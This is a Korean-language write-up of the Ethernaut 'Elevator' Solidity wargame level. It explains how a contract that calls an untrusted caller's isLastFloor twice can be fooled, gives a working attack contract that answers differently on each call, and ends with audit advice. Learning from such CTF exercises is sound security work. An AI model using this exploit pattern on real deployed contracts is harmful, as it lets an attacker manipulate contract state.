# Ethernaut Level 11: Elevator

> 한 줄 요약: **같은 질문을 두 번 하고, 남의 컨트랙트가 두 번 다 같은 대답을 할 거라 믿었다.**

## 목표
`top`을 `true`로

## 코드 (핵심)
```solidity
Building building = Building(msg.sender);     // 대답하는 쪽 = 나를 부른 쪽
if (!building.isLastFloor(_floor)) {          // 1번째 질문
    floor = _floor;
    top = building.isLastFloor(floor);        // 2번째 질문
}
```

## 생각 순서
1. `Building(msg.sender)`는 새로 만드는 게 아니라 그 주소에 **"이런 함수가 있다"는 이름표**를 붙이는 것. 내용이 정직한지는 검사하지 않는다.
2. EOA가 부르면 코드가 없어 revert, 컨트랙트가 부르면 **내 코드**가 대답한다.
3. 첫 번째는 `false`(if 통과), 두 번째는 `true`(top에 저장)면 된다 → 몇 번째 질문인지 세기.

## 풀이 (아이디어·구현 직접)
```solidity
contract ElevatorAttack {
    Elevator target;
    uint256 count;
    constructor(address _target) { target = Elevator(_target); }
    function attack() public { target.goTo(1); }
    function isLastFloor(uint256) external returns (bool) {
        if (count == 0) { count++; return false; }   // return 앞에서 올려야 한다
        return true;
    }
}
```

## 헷갈렸던 것
- `bool top = elevator.top();`은 그 순간의 **복사본**. 공격 뒤에는 다시 읽어야 한다 (`startTop`, `endTop`).

## 감사 체크
- 외부 컨트랙트의 대답을 여러 번 묻고 같을 거라 가정하지 않나? → 한 번만 묻고 저장
- 대답하는 상대를 공격자가 고를 수 있나?
